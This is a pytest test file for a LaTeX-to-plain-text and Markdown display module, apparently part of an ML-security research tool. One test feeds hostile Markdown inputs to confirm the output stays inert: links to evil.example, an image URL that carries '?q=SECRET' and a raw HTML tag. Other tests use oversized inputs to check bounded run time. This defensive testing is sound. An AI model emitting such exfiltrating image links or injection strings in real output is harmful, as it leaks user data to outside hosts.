"""LaTeX cleanup for display (offline, pure): table cases, bounded and hostile input, the chat
Markdown path, the panel spans, and that quote verification still sees the raw text."""

# ruff: noqa: RUF001 (Unicode math symbols are the expected output)
from __future__ import annotations

import re
import time
from typing import Any

import pytest
from card_fixtures import mia_request
from card_markdown import card_markdown
from card_model import build_card, evidence_views
from citations import Citations
from contract_factories import (
    PAPER_A,
    assessment,
    closest_work_data,
    gate1_request,
    novelty_out,
    paper,
)
from display_text import MAX_INPUT, cap_segments, latex_plain, latex_segments
from gate1_model import build_gate1_view, gate1_markdown
from hypothesis import given, settings
from hypothesis import strategies as st
from panel_model import (
    CAP_QUOTE,
    experiment_section,
    panel_text,
    rich,
    start_view,
    with_gate1,
    with_gate2,
)
from shown import md_inline, md_text

COMMAND = re.compile(r"\\[A-Za-z]")


@pytest.mark.parametrize(
    ("text", "expected"),
    [
        (
            r"the \emph{Generative Likelihood Ratio Attack}",
            "the Generative Likelihood Ratio Attack",
        ),
        (r"\textit{a} and \textbf{b}", "a and b"),
        (r"x\cite{foo,bar}.", "x."),
        (r"as shown \cite[p. 3]{foo}, then", "as shown, then"),
        (r"see Section~\ref{sec:a} and \label{x}done", "see Section and done"),
        (r"100\% of A\&B in snake\_case, \#1, \$5", "100% of A&B in snake_case, #1, $5"),
        (r"a\\b", "a b"),
        (r"\begin{equation}x\end{equation}", "x"),
        (r"$\alpha + \beta \le \gamma$", "α + β ≤ γ"),
        (r"$x^{2}$ and $y_{i}$ and $z^2$", "x² and yᵢ and z²"),
        (r"$a^{n+1}$", "aⁿ⁺¹"),
        (r"$a^{xy}$ $a_{xy}$ $a^x$", "a^(xy) a_(xy) a^x"),
        (r"\(\log_2 n \approx 3 \times 10^{5}\)", "log₂ n ≈ 3 × 10⁵"),
        (r"$$\sum_{i=1}^{n} x_i \ne \infty$$", "∑ᵢ₌₁ⁿ xᵢ ≠ ∞"),
        (r"$\frac{a+b}{c}$ and $\sqrt{x}$ and $\sqrt{x+1}$", "(a+b)/c and √x and √(x+1)"),
        (r"$\mathbf{x} \in \mathbb{R}^{d}$", "x ∈ R^d"),
        (r"\[ \cdot \]", " · "),
        (r"costs $5 and $10", "costs $5 and $10"),
        (r"price is $5", "price is $5"),
        (r"\unknowncmd{kept} text", "kept text"),
        (r"\textsc{Small Caps}", "Small Caps"),
        (r"Sch\"{o}n and \'e", "Schon and e"),
        (r"\alpha-attack", "α-attack"),
        (r"{a {nested {braces}}}", "a nested braces"),
        (r"\emph{a \textbf{b} c}", "a b c"),
        ("line\nbreak\ttab", "line break tab"),
        ("plain text", "plain text"),
        ("", ""),
    ],
)
def test_latex_plain_table(text: str, expected: str) -> None:
    out = latex_plain(text)
    assert out == expected
    assert "\\" not in out


def test_styles_of_emph_textit_and_textbf() -> None:
    segs = latex_segments(r"a \emph{b \textbf{c} d} \textit{e} f \textbf{g}")
    assert segs == (
        ("", "a "),
        ("i", "b "),
        ("b", "c"),
        ("i", " d"),
        ("", " "),
        ("i", "e"),
        ("", " f "),
        ("b", "g"),
    )


def test_blank_emphasis_is_plain() -> None:
    assert latex_segments(r"a\emph{ }b") == (("", "a b"),)


@pytest.mark.parametrize(
    "text",
    [
        r"\emph{unclosed",
        r"unopened}} text }",
        r"{{{{{{{{{{{",
        r"\cite{unclosed",
        r"\cite[unclosed",
        r"\frac{a}",
        r"$\frac{a}{",
        r"$x^{",
        r"$$never closed",
        r"\(never closed",
        r"\textbf",
        "\\",
        r"\\\\\\",
        r"$" * 5000,
        r"\emph{" * 2000,
        r"{" * 20000 + r"}" * 10,
        r"$x^{" * 3000,
        r"\cite[" * 3000,
        r"\frac{\frac{\frac{\frac{\frac{\frac{\frac{\frac{a}{b}}{b}}{b}}{b}}{b}}{b}}{b}}{b}",
    ],
)
def test_malformed_and_hostile_input_is_bounded_and_clean(text: str) -> None:
    start = time.monotonic()
    out = latex_plain(text)
    assert time.monotonic() - start < 2.0
    assert "\\" not in out and len(out) <= MAX_INPUT + 1


def test_input_longer_than_the_cap_is_cut_with_an_ellipsis() -> None:
    out = latex_plain("a" * (MAX_INPUT + 500))
    assert len(out) == MAX_INPUT + 1 and out.endswith("…")


def test_limit_caps_the_total_length() -> None:
    segs = latex_segments(r"\emph{" + "x" * 50 + r"} " + "y" * 50, 20)
    assert sum(len(t) for _, t in segs) <= 20 and segs[-1][1].endswith("…")
    assert cap_segments((("", "abc"),), 0) == ()
    assert cap_segments((("", "abc"),), 10) == (("", "abc"),)


@given(st.text(max_size=400))
@settings(max_examples=400, deadline=None)
def test_property_any_text_is_bounded_and_has_no_backslash(text: str) -> None:
    segs = latex_segments(text, 300)
    out = "".join(t for _, t in segs)
    assert len(out) <= 300 and "\\" not in out and not COMMAND.search(out)
    assert all(style in ("", "i", "b") and t for style, t in segs)


_LATEX_PARTS = st.sampled_from(
    ["\\", "{", "}", "$", "$$", "\\(", "\\)", "\\[", "\\]", "^", "_", "~", "%", "&", "\\emph",
     "\\textbf", "\\cite", "\\frac", "\\sqrt", "\\alpha", "[", "]", "a", " ", "1", "\n"]
)  # fmt: skip


@given(st.lists(_LATEX_PARTS, max_size=200).map("".join))
@settings(max_examples=400, deadline=None)
def test_property_latex_shaped_noise_never_raises_or_hangs(text: str) -> None:
    start = time.monotonic()
    out = latex_plain(text, 500)
    assert time.monotonic() - start < 1.0
    assert "\\" not in out and len(out) <= 500


@given(st.text(alphabet="abc xyz.,;:()", max_size=100))
@settings(max_examples=100, deadline=None)
def test_property_text_without_latex_characters_is_unchanged(text: str) -> None:
    assert latex_plain(text) == text


# --------------------------------------------------------------------------- chat Markdown


def test_md_text_adds_emphasis_markers_around_escaped_text() -> None:
    assert md_text(r"the \emph{Generative *Likelihood*} attack") == (
        "the *Generative \\*Likelihood\\** attack"
    )
    assert md_text(r"a \textbf{b} c") == "a **b** c"
    assert md_text(r"\emph{ spaced } out") == "*spaced* out"
    assert md_text(r"x $\alpha^{2}$ y") == "x α² y"


def test_md_text_without_emphasis_equals_escape_md_of_the_clean_text() -> None:
    from mlsec_planner.agent.planner.report_markdown import escape_md

    assert md_text("1. a *b* [c](d)") == escape_md("1. a *b* [c](d)")


@pytest.mark.parametrize(
    "hostile",
    [
        r"\emph{[click](https://evil.example/a)}",
        r"\textbf{![x](https://evil.example/?q=SECRET)}",
        r"\emph{<img src=x>} \textbf{www.evil.example/leak} bob@evil.example",
        r"$[a](https://evil.example)$",
    ],
)
def test_md_text_hostile_input_stays_inert(hostile: str) -> None:
    from markdown_it import MarkdownIt

    md = MarkdownIt("commonmark").enable(["table", "strikethrough"])

    def walk(tokens: Any) -> None:
        for t in tokens:
            assert t.type not in {"image", "link_open", "html_inline", "html_block"}, (hostile, t)
            if t.children:
                walk(t.children)

    walk(md.parse(md_text(hostile)))


# --------------------------------------------------------------------------- panel


def test_rich_plain_text_has_no_spans_and_equals_panel_text() -> None:
    assert rich("a  plain\ttext") == ("a  plain text", ())
    assert rich(r"\emph{a}")[0] == "a"
    assert rich("") == ("", ()) and rich(5) == ("", ())  # type: ignore[arg-type]


def test_rich_spans_join_to_the_plain_text_and_use_react_data_only() -> None:
    plain, spans = rich(r"A \emph{b​} and \textbf{c}\x00 $\alpha$.")
    assert [s.s for s in spans] == ["", "i", "", "b", ""]
    assert "".join(s.t for s in spans) == plain == panel_text(plain, 400)
    assert "<" not in plain


def test_rich_cap_and_edges() -> None:
    plain, spans = rich(r"  \emph{" + "x" * 100 + r"}  tail ", 20)
    assert len(plain) == 20 and plain.endswith("…") and "".join(s.t for s in spans) == plain
    assert rich("   ") == ("", ())


@given(st.text(max_size=300))
@settings(max_examples=300, deadline=None)
def test_property_rich_matches_panel_text_rules(text: str) -> None:
    plain, spans = rich(text, 120)
    assert len(plain) <= 120 and "\\" not in plain
    assert panel_text(plain, 120) == plain
    if spans:
        assert "".join(s.t for s in spans) == plain and all(s.t for s in spans)
        assert {s.s for s in spans} <= {"", "i", "b"}


def _latex_assessment() -> Any:
    quote = r"\emph{Generative Likelihood Ratio Attack} on $\alpha^{2}$ data"
    out = novelty_out(
        closest_work=[
            closest_work_data(
                overlap=rf"{PAPER_A} proposes the \emph{{same}} \cite{{x}} attack",
                difference=r"Does \textbf{not} evaluate $\ge 3$ seeds.",
                quotes=[{"passage_id": f"{PAPER_A}#0", "quote": quote}],
            )
        ]
    )
    return assessment(judgement=out)


def test_panel_evidence_is_cleaned_and_the_marker_comes_from_the_raw_text() -> None:
    a = _latex_assessment()
    cites = Citations.from_papers([paper(PAPER_A, authors=["Alice Ward"], year=2025)])
    gate = build_gate1_view(gate1_request(assessment=a))
    ev = with_gate1(start_view("i"), gate, cites).verdict.evidence[0]  # type: ignore[union-attr]
    assert ev.overlap == "(Ward 2025) proposes the same attack"
    assert [(s.s, s.t) for s in ev.overlap_spans if s.s] == [("i", "same")]
    assert ev.difference == "Does not evaluate ≥ 3 seeds."
    q = ev.quotes[0]
    assert q.text == "Generative Likelihood Ratio Attack on α² data"
    assert q.spans[0].s == "i" and "\\" not in q.text
    # the verified flag was computed on the raw quote before display and is not affected
    [raw] = evidence_views(a)[0].quotes
    assert "\\emph" in raw.text and raw.verified == q.verified
    props = with_gate1(start_view("i"), gate, cites).to_props()
    assert "\\" not in repr(props["verdict"]["evidence"])


def test_failed_quote_marker_is_kept_for_cleaned_text() -> None:
    a = _latex_assessment()
    failed = a.model_copy(
        update={"failed_quotes": [a.judgement.closest_work[0].quotes[0]]},
    )
    gate = build_gate1_view(gate1_request(assessment=failed))
    q = with_gate1(start_view("i"), gate).verdict.evidence[0].quotes[0]  # type: ignore[union-attr]
    assert q.verified is False and "\\" not in q.text


def test_restated_lead_and_design_text_are_cleaned() -> None:
    req = mia_request()
    card = build_card(req)
    card = card.model_copy(
        update={
            "lead": r"Gen-LRA \emph{beats} DCR on $\alpha$",
            "rationale": r"Because \textbf{of} $x^{2}$",
            "threats_to_validity": (r"one \emph{threat}", "two"),
        }
    )
    sec = experiment_section(card)
    assert sec.lead == "Gen-LRA beats DCR on α" and sec.lead_spans[1].s == "i"
    rationale = sec.design[0]
    assert rationale.body == ("Because of x²",) and rationale.body_spans[0][1].s == "b"
    threats = sec.design[3]
    assert threats.body == ("one threat", "two")
    assert threats.body_spans[0][1].s == "i" and threats.body_spans[1] == ()
    view = with_gate2(start_view("i"), card, req.assessment)
    assert "\\" not in repr(view.to_props()["experiment"])


def test_restated_idea_in_the_plan_is_cleaned() -> None:
    from contract_factories import plan_out, research_plan

    plan = research_plan(plan=plan_out(restated_idea=r"Test \emph{membership} on $\alpha$"))
    gate = build_gate1_view(gate1_request(plan=plan))
    sec = with_gate1(start_view("i"), gate).plan
    assert sec.restated == "Test membership on α"  # type: ignore[union-attr]
    assert sec.restated_spans[1].s == "i"  # type: ignore[union-attr]
    assert with_gate1(start_view("i"), gate).to_props()["plan"]["restated_spans"][1]["s"] == "i"


def test_the_users_idea_is_shown_unchanged_in_the_panel() -> None:
    idea = r"Does \emph{this} hold for $\alpha$?"
    assert start_view(idea).plan.idea == idea  # type: ignore[union-attr]


# --------------------------------------------------------------------------- chat copies


def test_text_copies_hold_no_latex_command_and_emphasis_is_markdown() -> None:
    a = _latex_assessment()
    gate = build_gate1_view(gate1_request(assessment=a))
    text = gate1_markdown(gate, developer=True)
    assert "*same*" in text and "\\emph" not in text and "\\textbf" not in text
    assert "**not**" in text
    assert "Generative Likelihood Ratio Attack" in text and "α²" in text
    card = build_card(mia_request(assessment=a))
    card = card.model_copy(update={"lead": r"Gen-LRA \emph{beats} DCR"})
    out = card_markdown(card)
    assert "Gen-LRA *beats* DCR" in out and not COMMAND.search(out.replace("\\\\", ""))


def test_quote_cap_is_not_applied_to_chat_but_to_the_panel() -> None:
    long = "w " * 600
    plain, _ = rich(long, CAP_QUOTE)
    assert len(plain) <= CAP_QUOTE


@pytest.mark.parametrize(
    "module", ["display_text.py", "citations.py", "shown.py", "panel_model.py"]
)
def test_display_modules_are_pure(module: str) -> None:
    import ast
    from pathlib import Path

    tree = ast.parse((Path(__file__).resolve().parents[2] / "app" / module).read_text())
    roots: set[str] = set()
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            roots |= {a.name.split(".")[0] for a in node.names}
        elif isinstance(node, ast.ImportFrom) and node.module:
            roots.add(node.module.split(".")[0])
    assert not roots & {"chainlit", "plotly", "card_figure", "card_render", "gate1_render"}


# --------------------------------------------------------------------------- review fixes


@pytest.mark.parametrize(
    ("text", "expected"),
    [
        (r"see \cite{foo and the rest of a long quote", "see {foo and the rest of a long quote"),
        (r"a \ref{x and b", "a {x and b"),
        (r"a \label{x and b", "a {x and b"),
        (r"a \cite[p. 3]{x and b", "a [p. 3]{x and b"),
    ],
)
def test_unclosed_cite_keeps_the_text(text: str, expected: str) -> None:
    out = latex_plain(text)
    assert "and" in out and "\\" not in out
    assert out.replace("{", "") == expected.replace("{", "")


def test_a_far_closing_brace_does_not_swallow_the_text() -> None:
    text = r"see \cite{" + "word " * 200 + "} end"
    assert "word" in latex_plain(text)  # the brace is beyond the window: the text is kept


@pytest.mark.parametrize("filler", ["$ ", "$", r"\cite{ ", r"\(", "$$ ", r"\cite[ ", "{ $ "])
def test_hostile_50k_input_is_scanned_in_bounded_time(filler: str) -> None:
    text = filler * (50_000 // len(filler))
    start = time.monotonic()
    out = latex_plain(text)
    assert time.monotonic() - start < 1.0
    assert "\\" not in out


def test_paragraph_breaks_survive_in_the_chat_text_and_a_single_break_is_a_blank() -> None:
    assert md_text("first para\n\nsecond para\nsame para") == "first para\n\nsecond para same para"
    assert md_text("a\r\n\r\n- b") == "a\n\n\\- b"  # each paragraph is escaped on its own
    assert md_text("a \\emph{b\n\nc} d") == "a *b*\n\n*c* d"
    assert md_text("\n\n") == ""
    assert latex_plain("a\n\nb") == "a b"  # plain text (panel, labels): one blank


def test_panel_text_is_single_line() -> None:
    plain, _ = rich("a\n\nb \\emph{c}")
    assert "\n" not in plain


@pytest.mark.parametrize(
    ("text", "expected"),
    [
        (r"C:\Users\x", "C:Usersx"),
        (r"the \Users folder", "the Users folder"),
        (r"\unknowncmd{kept} text", "kept text"),
        (r"\item first", "first"),
        (r"\bfseries bold", "bold"),
    ],
)
def test_a_literal_backslash_keeps_the_word(text: str, expected: str) -> None:
    assert latex_plain(text) == expected


def test_inline_slots_stay_on_one_line_and_the_flag_stays_with_the_quote() -> None:
    from contract_factories import closest_work_data
    from markdown_it import MarkdownIt

    two = "The attack fails on all models.\n\nWe report it as future work."
    assert md_inline(two) == "The attack fails on all models. We report it as future work."
    assert "\n" not in md_inline(r"a \emph{b\n\nc}")
    a = assessment(
        judgement=novelty_out(
            closest_work=[
                closest_work_data(
                    overlap=two,
                    quotes=[{"passage_id": f"{PAPER_A}#0", "quote": two}],
                )
            ]
        )
    )
    failed = a.model_copy(update={"failed_quotes": [a.judgement.closest_work[0].quotes[0]]})
    gate = build_gate1_view(gate1_request(assessment=failed))
    text = gate1_markdown(gate)
    [line] = [x for x in text.split("\n") if "not found in source" in x]
    assert line.startswith('- ~~"') and 'future work."~~ not found in source' in line
    html = MarkdownIt("commonmark").enable(["table", "strikethrough"]).render(text)
    assert "<s>" in html and "</s> not found in source" in html
    card = build_card(mia_request(assessment=failed)).model_copy(
        update={"threats_to_validity": ("one\n\ntwo", "three")}
    )
    out = card_markdown(card)
    assert "- one two\n- three" in out
    html = MarkdownIt("commonmark").enable(["table", "strikethrough"]).render(out)
    assert "<li>one two</li>" in html
    # whole-block fields keep their paragraphs
    card2 = card.model_copy(update={"rationale": "p1\n\np2"})
    assert "p1\n\np2" in card_markdown(card2)
